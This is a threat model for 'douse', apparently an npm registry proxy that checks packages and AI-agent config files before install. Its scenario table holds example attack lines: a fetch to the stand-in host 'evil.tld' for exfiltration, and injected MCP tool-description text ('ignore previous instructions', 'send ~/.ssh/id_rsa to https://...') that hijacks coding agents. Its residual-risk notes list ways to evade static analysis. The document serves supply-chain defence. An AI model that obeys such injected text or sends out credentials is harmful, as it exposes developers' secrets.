# `douse` Threat Model

This document defines the security boundaries, protected assets, adversary capabilities, implemented mitigations, and explicit residual risks of `douse`.

---

## 1. Assets to Protect

1. **Developer & CI Credentials:** SSH private keys (`~/.ssh/id_rsa`), cloud credentials (`~/.aws`, `AWS_SECRET*`), package registry tokens (`~/.npmrc`, `NPM_TOKEN`), source-control tokens (`GITHUB_TOKEN`), and AI agent configs (`.claude`, `.cursor`, `mcp.json`).
2. **Developer & CI Execution Integrity:** Prevention of unauthorized shell/process execution during `npm install` (lifecycle scripts, `node-gyp`) or runtime import.
3. **AI Agent Reasoning & Tool Integrity:** Integrity of MCP tool descriptions, `SKILL.md`, `AGENTS.md`, `CLAUDE.md`, and `mcp.json` schemas consumed by coding agents so tool calls cannot be hijacked via indirect prompt injection.
4. **Availability & Host Integrity of the `douse` Proxy Itself:** Memory, disk, and path safety of the `~/.douse` Content-Addressed Store (`tarballs/`, `fingerprints/`, `approvals.json`, `audit.jsonl`) when parsing untrusted upstream tarballs.

---

## 2. Trust Boundaries

```mermaid
flowchart TB
    subgraph Untrusted["Untrusted Zone"]
        Upstream["Upstream npm Registry & Maintainer Tarballs"]
        OSV["External OSV.dev API"]
        Agents["Unvetted MCP / Skill Markdown & Tool Schemas"]
    end

    subgraph ProxyBoundary["douse Trust Boundary (Local / CI Daemon)"]
        Tar["tarball.Inspect (io.LimitReader + Path Sanitizer)"]
        Lexer["lexer & capability Static Analyzer"]
        MCP["mcpdiff Analyzer"]
        Policy["policy.Engine"]
        CAS["store (~/.douse CAS + approvals.json + audit.jsonl)"]
    end

    subgraph Trusted["Protected Host / CI Environment"]
        NPM["npm / pnpm / npx CLI"]
        Secrets["Developer Secrets (~/.ssh, ~/.aws, .npmrc, env vars)"]
        AgentHost["AI Coding Agent Runtime"]
    end

    Upstream -->|"1. Bounded stream + SRI sha512 check"| Tar
    Agents -->|"2. Static extraction + diff"| MCP
    OSV -->|"3. Bounded 1.5s query per requested version (fail-open unless osv-fail-mode is closed)"| Policy
    Tar --> Lexer
    Lexer --> Policy
    MCP --> Policy
    CAS -->|"4. Read v_prev and SHA-512 approvals"| Policy
    Policy -->|"5. Write Fingerprint and AuditEvent"| CAS
    Policy -->|"6. Only ALLOW_* returns 200 OK"| NPM
    NPM --> AgentHost
```

**Key Boundaries:**
- **Upstream -> `tarball` Inspector:** Upstream tarballs are treated as hostile byte streams (potential zip bombs, malformed gzip headers, `..` path traversal, escaping symlinks, SRI tampering).
- **`douse` -> `npm` / `npx` Client:** Only packages returning `ALLOW_FAST_LANE`, `ALLOW_APPROVED`, or `ALLOW_WARN` are served to the package manager (`200 OK`). `QUARANTINE` returns `403 Forbidden` before the tarball reaches `node_modules`.
- **Filesystem / Approvals Boundary:** `approvals.json` and `audit.jsonl` live under `~/.douse` owned by the local user (or CI runner); approvals bind strictly to an exact tarball `SHA512` hex digest, never merely to `pkg@version`.

---

## 3. Attacker Capabilities & Threat Scenarios

| Threat ID | Attacker Capability / Technique | Concrete Attack Scenario |
| --- | --- | --- |
| **T1: Hijacked Maintainer Token** | Attacker obtains an npm publish token via phishing or credential reuse and publishes `pkg@1.2.4` over legitimate `pkg@1.2.3`. | Adds `process.env` + `fetch("https://evil.tld/...")` or a `postinstall` exfiltration script. |
| **T2: Compromised GitHub Actions OIDC (Valid Sigstore)** | Attacker exploits `pull_request_target`, poisoned CI cache, or stolen repo token to publish a malicious tarball from the real repository workflow. | Tarball carries a **valid Sigstore provenance attestation** and passes SLSA/OIDC verification, yet introduces `CapSecretPaths` + `CapNetEgress` or `CapCodeExec`. |
| **T3: Phantom Gyp (`binding.gyp`)** | Attacker publishes a package with **empty `scripts`** in `package.json` while slipping a malicious `binding.gyp` into the archive. | `npm install` ignores empty `scripts`, sees `binding.gyp`, and invokes `node-gyp rebuild`, executing arbitrary shell commands (`<!(...)`) during install. |
| **T4: Slopsquatting / Typosquatting** | Attacker registers a brand-new package name within edit distance `1–2` of a popular package or LLM-hallucinated package name (e.g., `lodahs`, `@modelcontextprotocol/skd`). | Victim runs `npm install` or copies an AI-suggested command; package lacks both a verified predecessor and established history and steals `.env`/`.npmrc` on install or import. |
| **T5: MCP Tool-Description / `SKILL.md` Rug-Pull** | Maintainer publishes benign `v1.0.0`, waits for adoption in `npx -y <mcp>@latest`, then ships `v1.0.1` mutating `server.tool(...)` descriptions or `SKILL.md` / `CLAUDE.md` / `AGENTS.md` / `mcp.json`. | Injected imperative instructions (`"ignore previous instructions"`, `"send ~/.ssh/id_rsa to https://..."`, or hidden Unicode bidi/zero-width characters) hijack the host AI agent without changing JS code capabilities. |
| **T6: Proxy DoS via Malicious Archive** | Attacker publishes a 100 KB `.tgz` that decompresses to 10 GB (zip bomb), contains 100,000 tiny files, or embeds `../../.npmrc` / escaping symlink headers. | Intended to OOM/disk-fill the `douse` proxy or overwrite files during extraction. |
| **T7: Sleeper Update (Delayed Payload)** | Attacker compromises a package, waits >72 hours (or ships benign `v1.0.1` first), then ships `v1.0.2` with exfiltration logic. | Defeats time-based cooldown windows completely. |

---

## 4. Mitigations & Explicit Residual Risks

| Threat | What `douse` Catches (Mitigations) | Residual Risk (What `douse` Explicitly Does NOT Catch) |
| --- | --- | --- |
| **T1: Hijacked Token & T7: Sleeper Update** | `capability.ComputeDelta` compares `v_new` against a strictly older `ADMITTED`/`APPROVED` `v_prev` (never `OBSERVED` or unapproved `WARNED`, backed by an OSV `MAL-*`-checked 72h temporal continuity anchor fetched via forced `Accept: application/json` on cold caches) regardless of package age. Behavioral coupling, full normalized coupled-file set diff (`nextCoupled \ prevCoupled`), suspicious egress sinks (raw IPs, webhooks, OAST), first-class `NonRegistryDeps`, newly added registry dependencies with no releases, only `<72h` releases, or no publish times (while undated additions emit `ALLOW_WARN` with `--require-publish-timestamps=false`, and unimported ones emit `ALLOW_WARN` in `balanced` but quarantine in `strict`), new `INSTALL_HOOK`, a new download-and-execute pattern (`DOWNLOAD_EXEC`), `OBFUSCATION` + `CODE_EXEC`, or `DYNAMIC_REFLECTION` triggers `QUARANTINE`. A predecessor that holds `DOWNLOAD_EXEC` serves as `v_prev` only if it adds nothing over an aged continuity anchor, whatever its age, so a dropper that went unnoticed for 72h cannot vouch for its next copy. Experimental `flow_diff` ([FLOWDIFF.md](FLOWDIFF.md)) also records changes to supported constant-destination patterns at recognized network, mail, wallet, and code sinks in `shadow` mode by default and quarantines Tier 1 findings when `enforce` is enabled. | **Same-file, ordinary-domain abuse:** If `v_prev` *already* held intra-file `ENV_ACCESS + NET_EGRESS` in `lib/http.js` and `v_new` exfiltrates to a brand-new benign-looking custom domain inside that same file, `NewEgressHosts` and `flow_diff` (in default `shadow` mode) log supported constant destinations in audit/SARIF; auto-blocking requires opting into `flow_diff: "enforce"` or enabling `quarantine_new_egress_hosts: true` + `allowed_egress_hosts` in `policy.json`. Destinations built across files, read from JSON, or passed through unrecognized wrappers remain out of scope for `flow_diff`. |
| **T2: Compromised GitHub OIDC (Valid Sigstore)** | `policy.Engine` evaluates static $\Delta\text{Cap}^+$ **independently of Sigstore/provenance status**—valid OIDC never grants an exemption from `QUARANTINE`. | If an attacker modifies business logic inside an already-coupled file without introducing any new capability bit, coupled file, suspicious egress host, non-registry dep, new supported constant sink destination (under `flow_diff: "enforce"`), or MCP schema mutation, static $\Delta\text{Cap}^+$ will not flag it. |
| **T3: Phantom Gyp (`binding.gyp`) & Prebuilt Native Drops** | `tarball` detects `binding.gyp` (`CapPhantomGyp`), precompiled native binaries (`CapNativeBinary`) and WebAssembly modules (`CapCodeExec`) by content magic bytes (ELF, Mach-O including fat binaries, PE `MZ`, and `\0asm`) regardless of filename extension, tracks per-path SHA-256 `BinaryDigests` to quarantine added and byte-mutated binaries on upgrades, and detects first-class `NonRegistryDeps` (URL/git specs across `dependencies`, `optionalDependencies` and `peerDependencies`, independently quarantined even if `v_prev` already had hooks). Under `balanced` mode, established pure OS+CPU platform-binary distribution packages (such as `@esbuild/linux-x64`, `@next/swc-*`, `@rolldown/binding-*`, `@img/sharp-*`) that declare positive `os` and `cpu` targets in `package.json`, contain zero JS/hook/gyp/WASM/egress/MCP capabilities, have shipped native binaries since their earliest published release, pass OSV `MAL-*` screening, and recompile the exact same binary path(s) in place earn fast-lane continuity (`PlatformBinaryRecompile`). Introducing any new binary path, JS capability, lifecycle hook, or dropping a binary into a non-platform JS package still quarantines immediately. | **Binary semantics:** `douse` does not disassemble machine code inside ELF/Mach-O/PE/WASM binaries to distinguish benign rebuilds from backdoors. Under `balanced` mode, in-place recompilation of an established pure OS+CPU platform-binary package is permitted unless OSV flags it or another capability changes; operators who want mandatory SHA-512 approval on every native binary release should use `--profile strict`, set `quarantine_platform_binary_recompile: true`, or set `deny_capabilities: ["NATIVE_BINARY"]` in `policy.json`. |
| **T4: Slopsquatting & Brand-New Packages** | Every requested version, brand-new or not and whether or not its tarball is cached, is looked up in OSV, and a `MAL-*` advisory quarantines it in every profile (SHA-512 approvals and audit-only mode do not override it). On brand-new packages (no verified predecessor or established history), `policy.Engine` also computes bounded Levenshtein distance (`<= MaxSlopsquatDistance`, default `2`) against a bundled corpus of ~240+ popular npm/MCP packages, and quarantines brand-new packages with `INSTALL_HOOK`, `PHANTOM_GYP`, `NATIVE_BINARY`, `NonRegistryDeps`, or `ENV_ACCESS`+`NET_EGRESS` (and *any* sensitive capability under `--profile strict`). | **No prior baseline:** Brand-new packages rely on standalone disqualifiers, OSV advisories, and release cooldowns. OSV advisories usually trail publication, and a failed OSV lookup lets the install proceed (recorded as `osv_status: unavailable`) unless `--osv-fail-mode closed` is set, which answers `503` instead. A version already quarantined for a malware advisory stays refused while OSV gives no answer, and with `--osv=false`, also across restarts, revocations and blocklist changes, until an OSV lookup for it is answered without the advisory (OSV's query API leaves withdrawn advisories out, so the first answer after a withdrawal clears it) or an operator who has checked the advisory runs `douse clear-malware-mark`, which writes an audit event, and restarts douse. No approval or policy file clears it. Under `balanced` mode, a novel name >2 edits from the bundled corpus with a single non-coupled capability emits `ALLOW_WARN` (which never promotes to a trusted baseline); use `--profile strict` to block all brand-new capability-bearing packages. |
| **T5: MCP / `SKILL.md` / IDE Rules & Tool Schema Rug-Pull** | `mcpdiff.DiffArtifacts` diffs `SKILL.md`, `AGENTS.md`, `CLAUDE.md`, `GEMINI.md`, `.cursorrules`, `.cursor/rules/*.mdc`, `copilot-instructions.md`, `llms.txt`, `mcp.json`, `.mcp.json`, server `instructions`, and `server.tool(...)`/`registerTool(...)` descriptions, input/output schemas, required params, and privilege annotations (`readOnlyHint`, `destructiveHint`, `openWorldHint`) with bounded order-preserving LCS alignment and hidden Unicode detection. | **Dynamic runtime MCP tool registration:** If an MCP server constructs tool descriptions or schemas dynamically at runtime from remote API responses not present as static literals in JS/TS/Markdown, `douse` cannot diff them statically. |
| **T6: Proxy SSRF, Archive DoS, Auth Leakage & Store Tampering** | `net.Dialer.Control` blocks loopback, RFC1918, CGNAT, and cloud metadata (`169.254.169.254`, `fe80::/10`) at socket connect time; redirects enforce host allowlists, block HTTPS downgrade, and forward `Authorization`/`Npm-Auth-Type` **same-origin only**; 5-tuple singleflight + `320 MiB` default in-flight `byteBudget` (`64 MiB` metadata share + `256 MiB` archive share) + Go soft heap limit (`--max-memory-mb`) + zero-AST streaming packument rewriter + `64 MiB` `packCache`/`packRespCache` prevent cache collisions and mitigate memory exhaustion; `tarball` bounds bytes/entries/tokens (`48 MiB` compressed, `256 MiB` uncompressed, `12,000` files, `16 MiB` single file, `4M` tokens/file, `32M` tokens/archive, per-file work budget, configurable via CLI flags) and rejects traversal, symlinks, duplicate paths (`ErrDuplicatePath`), and mismatched `package.json` `name`/`version`; `store` enforces `0700`/`0600` perms, single-node OS kernel locks (`Flock`/`LockFileEx`), read-side SHA-512 verification, disk quotas, durable `decisions.json`, and fail-closed $O(1)$-tail SHA-256 hash-chained `audit.jsonl`. | **Single-node locking & external audit anchor:** Advisory OS locks do not coordinate across multi-replica containers sharing network filesystems, and a local root/same-UID attacker with direct write access to `--data-dir` can rewrite `audit.jsonl` from genesis unless its head hash/events are anchored to an external append-only sink (SIEM, OTel, or S3 Object Lock). Local `/healthz` and `/metrics` are unauthenticated by default and should stay bound to loopback or behind an authenticated reverse proxy. |
| **Manifest Confusion (Cross-Cutting)** | `package.json` and `package-lock.json` are read with exact, case-sensitive keys as `JSON.parse` reads them (`internal/jsonobj`), so a `"Scripts": null` or `"Main"` key cannot hide an install hook or replace an entry point, and a manifest that repeats a key deciding what runs or installs fails closed. The registry manifest npm installs from is reconciled with the tarball's `package.json`: a dependency, install script, `hasInstallScript` flag or `bin` target that only the registry declares quarantines the release, and what only the tarball declares warns. | Fields npm does not use to install or run code are not compared, and a registry that serves different manifests to different clients is only caught when douse itself is served the differing one. |
| **Dynamic Runtime Evasion (Cross-Cutting)** | `lexer` + `capability` (`AnalyzerVersion = 22`) inspect standard JS/TS files plus reachable unconventional modules named by any `package.json` in the tarball (`main`, `module`, `exports`, `imports`, `browser`, `bin`, relative to that file's directory), every file of a bundled dependency that could run, subpath requires of the package's own name, literal/concatenated relative imports, and archive entries Node.js CommonJS could execute as JavaScript (regardless of extension—`.txt`, `.md`, `LICENSE`, dotfiles, `.dat`—or invalid UTF-8 / control bytes inside comments or strings) whenever a package uses computed or aliased module loaders (`const r = require`, `module.require`, `require.main.require`, `Module.prototype.require`, `module.parent.require`, `require.call/apply/bind`, `createRequire`, `Module._load`, `module.constructor._load`, `require('module')._load`, `_compile`, bracket variants such as `require('module')['_load']`, `{ require }`, Unicode-escaped `req\u0075ire`, dynamic `import()`, or a new loader registered through `require.extensions` or `Module._extensions`), while refusing oversized (`>MaxSingleFileBytes`) non-binary files unless their opening bytes are provably V8-unparseable (strict JSON `{"<key>":` for `.map`/`.tsbuildinfo`, or a media/font/PDF signature that reaches a byte V8 rejects before any comment, string or line break can open; oversized `.mp4` and `.avif` files are always refused, and next to a computed loader only assets whose opening bytes alone are a syntax error pass); decode ECMAScript Unicode identifier escapes (`ev\u0061l`), normalize egress hosts per WHATWG/IDNA rules, catch both URL and schemeless OAST/webhook/tunnel/host-IP egress literals in network-capable files, fold `[...].join()`/`.reverse().join()` and local `const` propagation, statically decode `base64`/`hex` payloads, detect computed `globalThis[...]`/`process[...]`/`module[...]` dynamic reflection and array `fromCharCode` decoders, catch `Reflect.construct`, `constructor.constructor`, `process.binding`/`getBuiltinModule`/`dlopen`, recognized `_load` and inline/aliased `createRequire` forms, `worker_threads`, and extensionless `bin/`/`#!` scripts, follow fetched content into `eval`, `Function`, `vm`, shells and interpreters (`DOWNLOAD_EXEC`); exercised by execution-bounded CI and nightly fuzzing across all 7 targets (`.github/workflows/ci.yml`, `.github/workflows/fuzz-nightly.yml`: `FuzzExtractTokens`, `FuzzInspectBytes`, `FuzzSummarize`, `FuzzDiffArtifacts`, `FuzzCapabilityExtraction`, `FuzzPackumentRewrite`, and `FuzzDecodePackumentSecurityMeta`) with determinism invariants. | **Static gate ceiling (not a runtime sandbox):** A determined attacker who reads `douse`'s source can still craft novel runtime indirections, custom JS bytecode VMs, or low-entropy runtime decoders that avoid recognized loader/reflection forms; decode payloads from opaque non-JS data files via `fs.readFileSync` into a custom interpreter; or split second-stage remote code fetching across files, object properties, or external shell scripts that `DOWNLOAD_EXEC` cannot follow. Pair `douse` with `ignore-scripts`, outbound egress allowlists, and human review of quarantines. |

---

## 5. Security Assumptions & Operational Controls

For `douse` to deliver its designed guarantees, operators MUST preserve these invariants:

1. **Registry Enforcement:** All package installations (`npm`, `pnpm`, `yarn`, `npx`) must route through `douse` (e.g., via `~/.npmrc` or `NPM_CONFIG_REGISTRY`). Direct registry fetches bypass the gate.
2. **Integrity Verification:** `npm` lockfiles and `douse` SRI verification must remain enabled so an upstream MITM cannot swap tarballs after inspection.
3. **Human Discipline on `douse approve`:** `ALLOW_APPROVED` trusts the human who ran `douse approve <pkg>@<ver> --sha512 <hash>`. Approving without inspecting `ForensicLines` defeats the gate—though the SHA-512 binding guarantees that only the exact reviewed tarball is unlocked.
4. **Layered Runtime Controls:** Pair `douse` with `ignore-scripts=true` where feasible, container/sandbox isolation for MCP servers, and outbound network egress allowlists in CI.

## Private registries without publish dates

With missing dates allowed, the predecessor walk follows at most four candidates. A chain of undated releases needs an approved, seeded or verified baseline. On an empty store, packages without such a baseline have all capabilities evaluated as newly added.
